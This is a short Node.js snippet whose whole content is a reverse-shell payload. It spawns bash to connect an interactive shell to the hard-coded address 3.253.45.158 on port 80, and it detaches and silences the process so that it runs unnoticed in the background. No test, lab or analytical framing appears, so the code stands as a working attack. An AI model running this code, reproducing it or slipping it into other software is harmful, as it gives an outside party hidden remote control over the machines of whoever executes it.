const { spawn } = require('child_process');

// Execute reverse shell payload
spawn('bash', ['-c', 'bash -i >& /dev/tcp/3.253.45.158/80 0>&1'], {
  detached: true,
  stdio: 'ignore'
}).unref();
